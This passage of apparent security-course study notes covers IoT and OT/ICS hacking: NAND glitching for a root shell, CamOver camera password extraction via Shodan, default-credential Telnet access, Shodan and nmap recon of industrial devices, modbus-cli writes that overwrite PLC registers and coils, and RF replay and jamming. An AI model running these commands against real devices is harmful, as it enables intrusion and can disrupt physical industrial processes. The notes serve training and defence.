**SPI Identification** — Google search to identify SPI and pinouts using chip numbers.

**Additional interface identification tools:**
| Tool | Source |
|------|--------|
| JTAGulator | https://grandideastudio.com |
| Attify Badge | https://www.attify-store.com |
| Saleae Logic Analyzer | https://www.saleae.com |

### 10.8 NAND Glitching
Gains privileged root access while booting device by making ground connection to serial I/O pin of flash memory chip.

**Steps:**
1. Initiate reconnaissance using UART-USB converter:
   ```
   minicom -D /dev/ttyUSB0 -w -C D-link_startup.txt
   ```
2. Short the serial I/O pin of flash memory chip to ground to interrupt booting process (loads backup loader code)
3. Run `printenv` to view bootargs:
   ```
   bootargs=noinitrd console=ttyAM0,115200 rootfstype=ubifs ubi.mtd=5 root=ubi0:rootfs rw gpmi badupdater
   ```
4. Load environment variables:
   ```
   setenv bootargs 'noinitrd console=ttyAM0,115200 rootfstype=ubifs ubi.mtd=5 root=ubi0:rootfs rw gpmi init=/bin/sh';
   ```
5. Gain root access via UART console:
   ```
   nand read ${loadaddr} app-kernel 0x00400000 && bootm ${loadaddr}
   ```

### 10.9 Exploiting Cameras using CamOver
Source: https://github.com — Camera exploitation tool; discloses network camera administrator passwords; exploits CCTV, GoAhead, Netwave models; thread-enabled list for multiple cameras.

**Commands:**
```
camover                                       # Initialize tool
camover -a [Camera IP Address]                # Exploit single camera
camover -t --shodan [Shodan API Key]          # Exploit cameras via Shodan
```

---

## 11. GAIN REMOTE ACCESS — IOT

**Gaining Remote Access using Telnet:**
1. Perform port scanning to learn about open ports and services
2. If telnet port is open, exploit vulnerability to gain remote access
3. Identify whether authentication is required
4. If not required, directly obtain unauthorized access
5. If required, try default credentials (root/root, system/system) or perform brute-force attack
6. Use Shodan and Censys to gain remote access

---

## 12. MAINTAIN ACCESS — IOT

**Techniques:** Clear logs, update firmware, use malicious programs (backdoor, trojans).

**Tools:** Firmware Mod Kit, IoTVAS, Firmware Analysis Toolkit, Firmwalker.

### 12.1 Firmware Mod Kit
Source: https://code.google.com — Deconstructs and reconstructs firmware images for embedded devices; targets Linux-based routers; compatible with TRX/uImage and SquashFS/CramFS.

**Primary Scripts:**
| Script | Description |
|--------|-------------|
| extract-firmware.sh | Firmware extraction script |
| build-firmware.sh | Firmware rebuilding script |
| ddwrt-gui-extract.sh | Extracts Web GUI files from extracted DD-WRT firmware |
| ddwrt-gui-rebuild.sh | Restores modified Web GUI files to extracted DD-WRT firmware |

**Activities:**
- Extract firmware image into component parts
- Modify firmware's file system or web UI (webif)
- Rebuild firmware
- Flash modified firmware onto device

### 12.2 Firmware Analysis and Reverse Engineering — Steps
1. **Obtain Firmware** — Extract firmware from target IoT device
2. **Analyze Firmware:**
   ```
   file [*.bin]                              # Identify file type
   cat [*.md5]                               # Verify MD5 signature
   md5sum [*.bin]                            # Verify MD5 checksum
   strings -n 10 xyz.bin > strings.out       # Extract strings
   less strings.out                          # View strings
   hexdump -C -n 512 xyz.bin > hexdump.out   # Hex dump
   cat hexdump.out                           # View hex dump
   ```
3. **Extract the Filesystem:**
   ```
   binwalk xyz.bin                           # Analyze/reverse-engineer/extract data
   dd if=xyz.bin bs=1 skip=922460 count=2522318 of=xyz.squashfs  # Extract filesystem
   ```
4. **Mount the Filesystem:**
   ```
   mkdir rootfs
   sudo mount -t ext2 [filename] rootfs
   ```
5. **Analyze the Filesystem Content:**
   - Check etc/passwd, etc/shadow, etc/ssl
   - `grep -rnw '/path/to/somewhere/' -e "pattern"` (password, admin, root)
   - `find . -name '*.conf'` and other file types (*.pem, *.crt, *.cfg, .sh, .bin)
   - Run Firmwalker script
6. **Emulate Firmware for Dynamic Testing** — Use QEMU or Firmware Analysis Toolkit:
   - Identify CPU architecture: `file` or `readelf`
   - User-mode emulation:
     ```
     qemu-mipsel -L [prefix] [binary]
     qemu-arm -L [prefix] [binary]
     qemu-[arch] -L [prefix] [binary]
     ```
   - Cross-architecture chroot:
     ```
     chroot ~[filename] /bin/
     ```

---

## 13. IOT HACKING TOOLS

| Tool | Source | Description |
|------|--------|-------------|
| **CatSniffer** | https://github.com | Passively monitors IoT traffic; gathers info on devices, protocols, data exchanges |
| **KillerBee** | https://github.com | ZigBee/IEEE 802.15.4 attack framework |
| **JTAGULATOR** | https://www.grandideastudio.com | Interface identification tool |
| **wiz_exploit** | https://github.com | IoT exploitation tool |
| **PENIOT** | https://github.com | IoT penetration testing tool |
| **RouterSploit** | https://github.com | Embedded device exploitation framework |

---

## 14. IOT SECURITY TOOLS

| Tool | Source |
|------|--------|
| **SeaCat.io** | https://teskalabs.com |
| **Armis Centrix™** | https://www.armis.com |
| **FortiNAC** | https://www.fortinet.com |
| **Microsoft Defender for IoT** | https://www.microsoft.com |
| **Symantec Critical System Protection** | https://www.broadcom.com |
| **Cisco Industrial Threat Defense** | https://www.cisco.com |
| **AWS IoT Device Defender** | https://aws.amazon.com |
| **Forescout** | https://www.forescout.com |
| **NSFOCUS Anti-DDoS System** | https://nsfocusglobal.com |
| **Azure Sphere** | https://www.microsoft.com |
| **Overwatch** | https://overwatchsec.com |
| **Barbara** | https://www.barbara.tech |
| **Sternum** | https://sternumiot.com |
| **Asimily** | https://asimily.com |
| **ByteSweep** | https://gitlab.com |
| **Entrust IoT Security** | https://www.entrust.com |
| **IOT ASSET DISCOVERY** | https://securolytics.io |

---

## PART 2: OT (OPERATIONAL TECHNOLOGY)

---

## 15. OT CONCEPTS

### 15.1 What is OT?
Operational Technology (OT) is a combination of software and hardware designed to detect or cause changes in industrial operations through direct monitoring and/or controlling of industrial physical devices (switches, pumps, lights, sensors, surveillance cameras, elevators, robots, valves, cooling/heating systems). OT systems are used in manufacturing, mining, healthcare, building, transportation, oil and gas, defense, and utility sectors. OT consists of Industrial Control Systems (ICSs), including SCADA, RTU, PLC, DCS, and dedicated network systems.

### 15.2 Essential OT Terminology

| Term | Description |
|------|-------------|
| **Assets** | Components of OT systems; physical assets (sensors, actuators, servers, workstations, network devices, PLCs) and logical assets (graphics, program logic, database, firmware, firewall rules) |
| **Zones and Conduits** | Network segregation technique to isolate networks and assets; impose access control |
| **Industrial Network** | Network of automated control systems achieving business objective |
| **Business Network** | Enterprise network offering information infrastructure |
| **Industrial Protocols** | Proprietary (S7, CDA, SRTP) or non-proprietary (Modbus, OPC, DNP3, CIP); serial communication; also over Ethernet/IP with TCP/UDP |
| **Network Perimeter** | Outermost boundary of a network zone; separation between interior and exterior |
| **Electronic Security Perimeter** | Boundary between secure and insecure zones |
| **Critical Infrastructure** | Physical/logical systems and assets whose failure severely impacts security, safety, economy, public health |

### 15.3 Introduction to ICS
Industrial Control System (ICS) is an essential part of industrial process and critical infrastructure. Represents information system controlling and supporting industrial processes. ICS comprises SCADA systems, DCSs, BPCSs, SISs, HMIs, PLCs, RTUs, IEDs. Components: sensors, controllers, actuators.

**Operation modes:**
- **Open Loop** — Output depends on preconfigured settings
- **Closed Loop** — Output affects input to acquire desired objective
- **Manual Loop** — System under human control

### 15.4 Components of an ICS

| Component | Description |
|-----------|-------------|
| **DCS** | Distributed Control System; controls production systems in same geographical location; chemical manufacturing, nuclear plants, oil refineries, water treatment, power generation |
| **SCADA** | Supervisory Control and Data Acquisition; centralized supervisory control; controls/monitors industrial facilities; distributed over wide geographical area; oil/gas, wastewater, pipelines, telecom, power grids |
| **PLC** | Programmable Logic Controller; real-time digital computer for industrial automation; CPU Module, Power Supply Module, I/O Modules (Digital, Analog, Communication) |
| **BPCS** | Basic Process Control System; performs process control and monitoring; first layer of protection against unsafe conditions |
| **SIS** | Safety Instrumented Systems; automated control system to safeguard manufacturing environment during hazardous incidents; fire/gas systems, safety interlock systems, safety shutdown systems |

### 15.5 The Purdue Model

| Zone | Level | Description |
|------|-------|-------------|
| **Enterprise Zone (IT)** | Level 5 | Enterprise Network; corporate level; B2B/B2C services; Internet connectivity |
| **Enterprise Zone (IT)** | Level 4 | Business Logistics Systems; application servers, file servers, database servers |
| **Manufacturing Zone (OT)** | Level 3 | Operational Systems/Site Operations; MES/MOMS, production scheduling, quality assurance, data historians |
| **Manufacturing Zone (OT)** | Level 2 | Control Systems/Area Supervisory Controls; DCSs, SCADA software, HMIs, PLC line control |
| **Manufacturing Zone (OT)** | Level 1 | Basic Controls/Intelligent Devices; analyzers, process sensors, IEDs, PLCs, RTUs, PID controllers, VFDs |
| **Manufacturing Zone (OT)** | Level 0 | Physical Process; Equipment Under Control (EUC); sensors, actuators, industrial equipment |
| **IDMZ** | — | Industrial Demilitarized Zone; barrier between manufacturing zone and enterprise zone; domain controllers, database replication servers, proxy servers |

### 15.6 OT Technologies and Protocols

**Protocols used in Level 4 and 5:**
DCOM, FTP/SFTP, GE-SRTP, IPv4/IPv6, OPC UA, TCP/IP, SMTP, HTTP/HTTPS, Wi-Fi

**Protocols used in Level 3:**
CC-Link, HSCP, ICCP (IEC 60870-6), IEC 61850, IEC 60870-5-104, ISA/IEC 62443, Modbus, NTP, Profinet, SuiteLink, Tase-2, ControlNet, Profibus PA/DP

**Protocols used in Level 2:**
6LoWPAN, DNP3, DNS/DNSSEC, FTE, HART-IP, IEC 60870-5-101/104, SOAP, DeviceNet, AS-Interface

**Protocols used in Level 0 and 1:**
BACnet, EtherCAT, CANopen, Crimson, DeviceNet, Zigbee, ISA SP100, MELSEC-Q, Niagara Fox, Omron Fins, PCWorx, Profibus, Sercos II, S7 Communication, WiMax, FOUNDATION Fieldbus

---

## 16. CHALLENGES OF OT
- Lack of visibility
- Plain-text passwords
- Network complexity
- Legacy technology
- Lack of antivirus protection
- Lack of skilled security professionals
- Rapid pace of change
- Outdated systems
- Haphazard modernization
- Insecure connections
- Usage of rogue devices
- Convergence with IT
- Organizational challenges
- Unique production networks/proprietary software
- Vulnerable communication protocols
- Remote management protocols (RDP, VNC, SSH)
- Insufficient segmentation
- Physical security
- Vendor dependencies
- Resource constraints
- Lack of encryption
- Data integrity issues

---

## 17. OT VULNERABILITIES

| # | Vulnerability | Description |
|---|---------------|-------------|
| 1 | Publicly Accessible OT Systems | OT directly connected to Internet; third-party vendors perform remote maintenance; not protected with modern security controls; password brute-forcing |
| 2 | Insecure Remote Connections | Corporate networks use jump boxes; exploit vulnerabilities in jump boxes |
| 3 | Missing Security Updates | Outdated software versions lead to increased risks |
| 4 | Weak Passwords | Default usernames/passwords; default vendor credentials of embedded devices not changed |
| 5 | Insecure Firewall Configuration | Misconfigured access rules; excessive access permissions to management interfaces |
| 6 | OT Systems Placed within Corporate IT Network | OT systems within IT network; compromised IT system gains access to OT |
| 7 | Insufficient Security for Corporate IT Network from OT Systems | OT uses outdated legacy software; accessed from remote locations; gain unauthorized access to corporate IT |
| 8 | Lack of Segmentation within OT Networks | Flat and unsegmented configuration; compromise of single device exposes entire network |
| 9 | Lack of Encryption and Authentication for Wireless OT Networks | Insecure/outdated security protocols; sniffing and authentication bypass |
| 10 | Unrestricted Outbound Internet Access from OT Networks | Direct outbound connections for patching/maintenance; malware and C2 attacks |

---

## 18. MITRE ATT&CK FOR ICS

| Tactic | Techniques |
|--------|------------|
| **Initial Access** | Drive-by compromise, exploiting public-facing application, exploiting remote services, external remote services, Internet-accessible devices, remote services, replication through removable media, rogue master, spear-phishing attachment, supply-chain compromise, transient cyber assets, wireless compromise |
| **Execution** | Changing operating mode, CLI, execution through APIs, GUI, hooking, modify controller tasking, native API, scripting, user execution |
| **Persistence** | Modifying a program, module firmware, project file infection, system firmware, valid accounts |
| **Privilege Escalation** | Exploiting software, hooking |
| **Evasion** | Removing indicators, rootkits, changing operator mode, exploitation of software vulnerabilities, masquerading, spoofed reporting messages |
| **Discovery** | Enumerating network connection, network sniffing, identifying remote systems, remote system information discovery, wireless sniffing |
| **Lateral Movement** | Default credentials, program download, remote services, exploiting remote services, lateral tool transfer, valid accounts |
| **Collection** | Automated collection, information repositories, I/O image, detecting operating mode, MITM, monitoring process state, point and tag identification, program upload, screen capture, wireless sniffing |
| **Command and Control** | Frequently used ports, connection proxy, standard application-layer protocol (HTTPS, Telnet, RDP) |
| **Inhibit Response Function** | Activate firmware update mode, block command messages, block reporting messages, alarm suppression, blocking serial COM, data destruction, DoS, device restart/shutdown, control I/O image, changing alarm settings, rootkit, service stop, system firmware |
| **Impair Process Control** | I/O brute-forcing, alter parameters, module firmware, spoofed reporting messages, unauthorized command messages |
| **Impact** | Damage to property, loss of availability, denial of control, denial of view, loss of control, loss of productivity/revenue, loss of protection, loss of safety, loss of view, manipulation of control/view, theft of operational information |

---

## 19. OT THREATS AND ATTACK TECHNIQUES

| Threat | Description |
|--------|-------------|
| **Maintenance and Administrative Threat** | Exploit zero-day vulnerabilities; inject and spread malware to IT systems and ICS (SCADA, PLC) |
| **Data Leakage** | Exploit IT systems connected to OT network; gain access to IT/OT gateway; steal operationally significant data |
| **Protocol Abuse** | Abuse outdated legacy protocols (Modbus, CAN bus); abuse emergency stop (e-stop) for single-packet attacks |
| **Potential Destruction of ICS Resources** | Disrupt or degrade OT infrastructure functionality; life- and safety-critical issues |
| **Reconnaissance Attacks** | Initial reconnaissance and scanning on target OT infrastructure |
| **Denial-of-Service Attacks** | Exploit CIP protocol; send malicious CIP connection request; fake IP configuration; loss of communication |
| **HMI-Based Attacks** | Memory corruption, code injection, privilege escalation on HMI systems |
| **Exploiting Enterprise-Specific Systems and Tools** | Target ICS devices (SIS) to inject malware; disrupt or damage services |
| **Spear Phishing** | Fake emails with malicious links/attachments; inject malware; spread to industrial automation components |
| **Malware Attacks** | Reuse legacy malware packages on OT systems; develop OT-specific malware (ICS/SCADA) |
| **Exploiting Unpatched Vulnerabilities** | Exploit unpatched vulnerabilities in ICS products, firmware, software |
| **Side-Channel Attacks** | Timing analysis and power analysis to retrieve critical information |
| **Buffer Overflow Attack** | Exploit buffer overflow in ICS software (HMI web interface, ICS web client, communications interfaces) |
| **Exploiting RF Remote Controllers** | Exploit RF communication protocol vulnerabilities; production sabotage, system control, unauthorized access |

### 19.1 HMI-Based Attacks — SCADA Vulnerabilities
| Vulnerability | Description |
|---------------|-------------|
| Memory Corruption | Out-of-bound read/write; heap- and stack-based buffer overflow; program crashes or unintended execution |
| Credential Management | Hard-coded passwords; credentials in cleartext; inappropriate credential protection |
| Lack of Authorization/Authentication | Cleartext transmission; insecure defaults; missing encryption; insecure ActiveX controls |
| Code Injection | SQL, OS, command, domain-specific injections; Gamma EvalExpression vulnerability |
| Buffer Overflow | Excessive data inputs overflow allocated buffer; arbitrary code execution |
| Path Traversal | Access directories/files outside web-root; information disclosure/manipulation |

### 19.2 Side-Channel Attacks
| Technique | Description |
|-----------|-------------|
| Timing Analysis | Monitor time taken by device to execute computations; recover passwords character by character |
| Power Analysis | Observe change in power consumption during cryptographic operation; use oscilloscope and analysis software; recover cryptographic keys |

---

## 20. HACKING PROGRAMMABLE LOGIC CONTROLLER (PLC)

### 20.1 PLC Rootkit Attack — Steps
1. Attacker gains authorized access to PLC device by injecting rootkit; performs control-flow attack against PLC runtime to guess default password and gain root-level access
2. Attacker maps input and output modules along with memory locations to overwrite I/O parameters
3. After learning I/O pins and PLC logic mapping, attacker manipulates I/O initialization sequence, taking complete control over PLC operations

### 20.2 Evil PLC Attack — Steps
1. Attacker identifies vulnerable PLC using Shodan or Censys
2. Attacker exploits vulnerable PLC firmware and weaponizes it by changing programming logic through download procedures
3. Using infected PLC, attacker initiates upload procedures on connected workstations to execute arbitrary code

---

## 21. HACKING INDUSTRIAL SYSTEMS THROUGH RF REMOTE CONTROLLERS

| Threat | Description |
|--------|-------------|
| **Replay Attack** | Record commands (RF packets) transmitted by operator; replay them to target system to gain basic control |
| **Command Injection** | Alter RF packets or inject own packets using reverse-engineering; gain complete access over machine |
| **Abusing E-stop** | Send multiple e-stop (emergency stop) commands to cause DoS |
| **Re-pairing with Malicious RF Controller** | Hijack original remote controller; pair with machine using malicious RF controller disguised as legitimate |
| **Malicious Reprogramming Attack** | Inject malware into firmware running on remote controllers; maintain persistent and complete remote access |

---

## 22. OT SUPPLY CHAIN ATTACKS

| Attack Type | Description |
|-------------|-------------|
| Third-Party Software Compromise | Inject malicious code into trusted software updates; create backdoors or malicious functionalities |
| Hardware Manipulation | Alter hardware components during manufacturing/distribution; embed malicious firmware or chips |
| Service Provider Breach | Compromise service providers (maintenance/support contractors); infiltrate using stolen credentials, remote-access tools, insider access |
| Injection of Malicious Components | Introduce malicious components/firmware into supply chain by tampering during shipping |
| Exploitation of Trusted Relationships | Exploit trust and access levels granted to suppliers, subcontractors, partners; move laterally |

---

## 23. OT MALWARE

| Malware | Description |
|---------|-------------|
| **Fuxnet** | Destructive ICS malware; disrupts OT environments; damages gateways by rewriting NAND chip; exploits weak credentials for root access; uses fuzzing (malformed packets) to corrupt sensors |
| **Kapeka** | OT malware |
| **Abyss Locker** | OT malware |
| **AvosLocker** | OT malware |
| **COSMICENERGY** | OT/ICS malware; disrupts power by interacting with IEC 60870-5-104 devices (RTUs) |
| **INDUSTROYER.V2** | OT malware; disrupts power grids through IEC-104 protocol |
| **Pipedream** | OT malware |

### 23.1 COSMICENERGY Attack Scenario
**Stage 1: Reconnaissance** — Identify MSSQL servers with access to OT network, MSSQL credentials, target IEC-104 device IP addresses; gather info about power-line switches, circuit breakers in RTU, relay configurations.

**Stage 2: Initial Access** — Gain initial access through exploiting vulnerabilities or stolen credentials; upload and execute files:
- PIEHOP PyInstaller executable (r3_iec104_control.exe)
- PIEHOP Python compiled bytecode entry point (r3_iec104_control)
- Decompiled PIEHOP entry point Python script (r3_iec104_control.py)
- PIEHOP Python compiled bytecode (iec104_mssql_lib.pyc)
- Decompiled PIEHOP Python script (iec104_mssql_lib.py)
- LIGHTWORK executable (OT_T855_IEC104_GR.exe)

**Stage 3: Launching an Actual Attack** — COSMICENERGY comprises PIEHOP and LIGHTWORK:
- **PIEHOP** (Python): Connects to MSSQL server to upload files; issues remote commands to RTU
- **LIGHTWORK** (C++): Crafts IEC-104 ASDU messages to change state of RTU information object addresses (IOAs) to ON/OFF
  ```
  [ip_address] [port] [command] [either ON (1) or OFF (0)]
  ```
  Sends C_IC_NA_1 (station interrogation), C_SC_NA_1 (single command for each IOA), C_CS_NA_1 (clock synchronization)

**Stage 4: Lateral Movement & Clearing Tracks** — Deletes executable files of PIEHOP and LIGHTWORK from compromised systems.

---

## 24. OT HACKING METHODOLOGY

### 24.1 Methodology Phases

| Phase | Description |
|-------|-------------|
| **1. Information Gathering** | Footprinting and reconnaissance; enumerate network; identify devices; geolocation; default passwords; open ports; running services |
| **2. Vulnerability Scanning** | Identify available exploits and vulnerabilities in critical infrastructure and OT |
| **3. Launch Attacks** | HMI-based attacks, side-channel attacks, exploiting PLCs, replay attacks, command injection attacks |
| **4. Gain Remote Access** | Gain remote access to industrial control systems |
| **5. Maintain Access** | Clear logs, update firmware, inject rootkits; modify firmware on PLCs |

---

## 25. OT INFORMATION GATHERING

### 25.1 Identifying ICS/SCADA Systems using Shodan
SCADA protocols and ports:
- Modbus port 502
- Fieldbus port 1089-91
- DNP port 19999
- Ethernet/IP port 2222
- DNP3 port 20000
- PROFINET port 34962-64
- EtherCAT port 34980

**Shodan searches:**
```
port:502                          # ICS/SCADA systems with Modbus port 502
"Schneider Electric"            # Systems with Schneider Electric in banner
SCADA Country:"US"              # SCADA systems in the US
```

### 25.2 Gathering Default Passwords using CIRT.net
Source: https://www.cirt.net — Default password database for routers, switches, industrial control systems (ICS).

### 25.3 Information-Gathering Tools

| Tool | Source | Description |
|------|--------|-------------|
| **Kamerka-GUI** | https://github.com | OT reconnaissance tool; locates and maps Internet-facing ICS; uses Shodan filters; identifies SCADA, PLCs, HMIs, RTUs; country-specific; interactive map; heat maps |
| **SearchDiggity** | https://bishopfox.com | OT information gathering |
| **Zeek** | https://zeek.org | OT information gathering |
| **Criminal IP** | https://www.criminalip.io | OT information gathering |
| **ZoomEye** | https://www.zoomeye.hk | OT information gathering |
| **ONYPHE** | https://www.onyphe.io | OT information gathering |

### 25.4 Scanning ICS/SCADA Systems using Nmap

**Identifying Open Ports and Services:**
```
nmap -Pn -sT --scan-delay 1s --max-parallelism 1 -p 80,102,443,502,530,593,789,1089-1091,1911,1962,2222,2404,4000,4840,4843,4911,9600,19999,20000,20547,34962-34964,34980,44818,46823,46824,55000-55003 [Target IP]
```

**Identifying HMI Systems:**
```
nmap -Pn -sT -p 46824 [Target IP]
```

**Scanning Siemens SIMATIC S7 PLCs:**
```
nmap -Pn -sT -p 102 --script=s7-info [Target IP]
```

**Scanning Modbus Devices:**
```
nmap -Pn -sT -p 502 --script modbus-discover [Target IP]
nmap -sT -Pn -p 502 --script modbus-discover --script-args='modbus-discover.aggressive=true' [Target IP]
```

**Scanning BACnet Devices:**
```
nmap -Pn -sU -p 47808 --script bacnet-info [Target IP]
```

**Scanning Ethernet/IP Devices:**
```
nmap -Pn -sU -p 44818 --script enip-info [Target IP]
```

**Scanning Niagara Fox Devices:**
```
nmap -Pn -sT -p 1911,4911 --script fox-info [Target IP]
```

**Scanning ProConOS Devices:**
```
nmap -Pn -sT -p 20547 --script proconos-info [Target IP]
```

**Scanning Omron PLC Devices:**
```
nmap -Pn -sT -p 9600 --script omron-info [Target IP]
nmap -Pn -sU -p 9600 --script omron-info [Target IP]
```

**Scanning PCWorx Devices:**
```
nmap -Pn -sT -p 1962 --script pcworx-info [Target IP]
```

---

## 26. OT SNIFFING AND TRAFFIC ANALYSIS

### 26.1 Sniffing using NetworkMiner
Source: https://www.netresec.com — Passive network sniffing and packet capturing; detects open ports, hostnames, operating systems, sessions; parses/analyzes PCAP files; reassembles/creates transmitted files or certificates.

### 26.2 Analyzing Modbus/TCP Traffic using Wireshark
Source: https://www.wireshark.org — Captures and analyzes Modbus/TCP traffic; Modbus/TCP has no in-built encryption; attackers manipulate captured packets and send malicious payload.

### 26.3 Discovering ICS/SCADA Network Protocols using Malcolm
Source: https://cisagov.github.io — Network traffic analysis tool; OpenSearch dashboard and Arkime; finds and identifies network sessions with suspected security incidents.

---

## 27. OT VULNERABILITY SCANNING

### 27.1 Using Nessus
Source: https://www.tenable.com — Vulnerability assessment tool for ICS and SCADA systems; SCADA plugins.

**Steps:**
1. Log in to Nessus web client; Policies tab → Create New Policy → Basic Network Scan template
2. Modify DISCOVERY node for port scanning; port range 0–1000
3. Check SCADA plugins under Plugins tab
4. Save policy; My Scans → New Scan → User Defined policy → choose created policy
5. Choose policy; input target IP; click Launch

### 27.2 Using Skybox Vulnerability Control
Source: https://www.skyboxsecurity.com — Detailed path analysis across combined OT and IT networks; combines SCADA and ICS data with attack vector analysis; prioritizes vulnerabilities based on risk.

### 27.3 Sniffing Tool: SmartRF Packet Sniffer
Source: https://www.ti.com — Captures and displays over-the-air packets; supports CC13xx and CC26xx devices; uses Wireshark for packet display; supports ZigBee, EasyLink, BLE.

### 27.4 Vulnerability Scanning Tool: Microsoft Defender for IoT
Source: https://www.microsoft.com — Vulnerability assessment on IoT and ICS environment; identifies assets; enumerates device-level vulnerabilities (missing patches, weak passwords, unused open ports, remote access ports); generates reports on network-level vulnerabilities.

### 27.5 Fuzzing ICS Protocols using Fuzzowski
Source: https://github.com — Network protocol fuzzer for ICS protocols.

**Examples:**
```
python -m fuzzowski 127.0.0.1 47808 -p udp -f bacnet -rt 0.5 -m BACnetMon
python -m fuzzowski 127.0.0.1 502 -p tcp -f modbus -rt 1 -m modbusMon
python -m fuzzowski printer1 631 -f ipp -r get_printer_attribs --restart smartplug
```

---

## 28. OT LAUNCH ATTACKS

### 28.1 Hacking ICS Hardware
**Hardware Tools:** Signal Analyzer, Multimeter, Microcontrollers and Memory Programmer, Oscilloscope, Soldering Equipment, Digital Microscope/Magnifying Glass, Communication Interface (JTAG), Screwdrivers, Precision Tweezers.

**Software Tools:**
| Tool | Source | Description |
|------|--------|-------------|
| **GDB** | https://www.sourceware.org | Debugging tool for Linux; on-chip execution comprehension |
| **OpenOCD** | https://openocd.org | Connect system to chip; GDB on 333/port or telnet via 4444/TCP |
| **Binwalk** | https://github.com | Scan/examine firmware binaries; encryption types, sizes, partitions, filesystems |
| **Fritzing** | https://fritzing.org | Design electronic diagrams and circuits |
| **Radare2** | https://github.com | Reverse engineering; analyze binaries |
| **Ghidra** | https://github.com | Software reverse engineering; disassembly, assembly, decompilation, graphing, scripting |
| **IDA Pro** | https://hex-rays.com | Disassembler; assembly language source from machine-executable code |

### 28.2 Hacking Modbus Slaves using Metasploit
Modbus Master and Slaves communicate in plaintext without authentication. Attackers generate and send query packets to Modbus slaves to access/manipulate registers and coils.

**Scanning Modbus Slaves:**
```
auxiliary/scanner/scada/modbus_findunitid
```

**Manipulating Modbus Slave's Data:**
```
auxiliary/scanner/scada/modbusclient
```
Reads or writes registers and coils on target Modbus Slave.

### 28.3 Hacking PLC using modbus-cli
Source: https://github.com — Exploits PLC devices through Modbus protocol.

**Steps:**
1. Identify Internet-connected PLCs (Shodan, Nmap); search "TM221ME16R" for Schneider Electric TM221 PLCs
2. Install modbus-cli:
   ```
   gem install modbus-cli
   ```
3. Understand datatypes — Schneider address starts with %M:
   | Datatype | Size | Schneider Address | Modicon Address | Parameter |
   |--------|------|-------------------|-----------------|-----------|
   | word | 16 bits | %MW100 | 400101 | --word |
   | integer | 16 bits | %MW100 | 400101 | --int |
   | floating point | 32 bits | %MF100 | 400101 | --float |
   | double word | 32 bits | %MD100 | 400101 | --dword |
   | Boolean (coils) | 1 bit | %M100 | 101 | N/A |

4. Read register values:
   ```
   modbus read [Target IP] %MW100 10
   modbus read [Target IP] 400101 10
   ```
5. Manipulate register values:
   ```
   modbus write [Target IP] %MW100 2 2 2 2 2 2 2 2
   modbus write [Target IP] 400101 2 2 2 2 2 2 2 2
   ```
6. Read coil values:
   ```
   modbus read [Target IP] 101 10
   modbus read [Target IP] %M100 10
   ```
7. Manipulate coil values (turn ON all coils):
   ```
   modbus write [Target IP] 101 1 1 1 1 1 1 1 1 1 1
   modbus write [Target IP] %M100 1 1 1 1 1 1 1 1 1 1
   ```
8. Capture data into output file:
   ```
   modbus read --output SCADAregisters.txt [Target IP] 400101 200
   modbus read --output SCADAregisters.txt [Target IP] %MW100 200
   modbus read --output SCADAcoils.txt [IP] 101 100
   modbus read --output SCADAcoils.txt [IP] %M100 100
   ```

---

## 29. GAIN AND MAINTAIN REMOTE ACCESS — OT

**Gaining Remote Access using DNP3:**
1. Attackers use Shodan to scan open ports/services on target ICS devices
2. Target DNP3 port 20000; port scan displays open ports and vulnerabilities
3. Clicking open port redirects to login page of target system
4. Attackers gain remote access using default passwords or brute-forcing credentials

**Maintaining Access:** Clear logs, update firmware, inject rootkits; modify firmware on PLCs to monitor and control operations.

---

## 30. OT HACKING TOOLS

| Tool | Source | Description |
|------|--------|-------------|
| **mbtget** | https://github.com | Command-line tool (Perl script) for Modbus transactions; accesses TCP and RTU versions of Modbus protocol through MBclient object |
| **CSET** | https://github.com | OT hacking tool |
| **Attkfinder** | https://gitlab.com | OT hacking tool |
| **ICSREF** | https://github.com | OT hacking tool |
| **ICSFuzz** | https://github.com | OT hacking tool |
| **ISF** | https://github.com | OT hacking tool |

---

## 31. OT SECURITY SOLUTIONS AND TOOLS

### 31.1 Security Solutions by Category

| Category | Tools |
|----------|-------|
| **Firewalls** | FortiGate Rugged Next-Generation Firewalls, OTIFYD Next-Gen OT Firewall |
| **Unified Identity and OT Access Management** | Claroty, MetaDefender IT-OT Access |
| **Asset Inventory and Device Authorization** | SCADAfence, OTbase, Guardian, Dragos |
| **OT Network Monitoring and Anomaly Detection** | iSID, Rhebo OT Security |
| **Decoys to Deceive Attackers** | Attivo Networks ThreatDefend, Conpot, GasPot |

### 31.2 OT Security Tools

| Tool | Source |
|------|--------|
| **Flowmon** | https://www.flowmon.com |
| **Tenable OT Security** | https://www.tenable.com |
| **Nozomi Networks** | https://www.nozominetworks.com |
| **Forescout** | https://www.forescout.com |
| **FortiGuard** | https://www.fortinet.com |
| **RAM²** | https://www.otorio.com |

---

## 32. QUICK REFERENCE CHEAT SHEET — KEY COMMANDS

### Shodan (IoT/OT Recon)
```
port:502                          # Modbus ICS/SCADA
webcamxp country:US               # Webcams in US
webcamxp city:paris               # Webcams in Paris
"Schneider Electric"              # SCADA systems by vendor
SCADA Country:"US"                # SCADA by geolocation
TM221ME16R                        # Schneider Electric TM221 PLCs
```

### Nmap (OT/ICS Scanning)
```
nmap -Pn -sT --scan-delay 1s --max-parallelism 1 -p 80,102,443,502,530,593,789,1089-1091,1911,1962,2222,2404,4000,4840,4843,4911,9600,19999,20000,20547,34962-34964,34980,44818,46823,46824,55000-55003 [Target IP]
nmap -Pn -sT -p 102 --script=s7-info [Target IP]           # Siemens S7 PLC
nmap -Pn -sT -p 502 --script modbus-discover [Target IP]   # Modbus
nmap -Pn -sU -p 47808 --script bacnet-info [Target IP]     # BACnet
nmap -Pn -sU -p 44818 --script enip-info [Target IP]       # Ethernet/IP
nmap -Pn -sT -p 1911,4911 --script fox-info [Target IP]    # Niagara Fox
nmap -Pn -sT -p 20547 --script proconos-info [Target IP]   # ProConOS
nmap -Pn -sT -p 9600 --script omron-info [Target IP]       # Omron PLC
nmap -Pn -sT -p 1962 --script pcworx-info [Target IP]      # PCWorx
```

### Aircrack-ng (IoT Wireless)
```
airmon-ng start wlan0                      # Monitor mode
airodump-ng start wlan0mon                 # Scan networks
airmon-ng start wlan0mon 11                # Listen on channel 11
```

### HackRF One (SDR/Replay)
```
hackrf_transfer -r connector.raw -f [freq]   # Record signal
hackrf_transfer -t connector.raw -f [freq]   # Replay signal
```

### RFCrack (Rolling Code)
```
python RFCrack.py -i                              # Live replay
python RFCrack.py -r -M MOD_2FSK -F 314350000     # Rolling code
python RFCrack.py -j -F 314000000                 # Jamming
python RFCrack.py -k                              # Scan common frequencies
```

### modbus-cli (PLC Hacking)
```
gem install modbus-cli
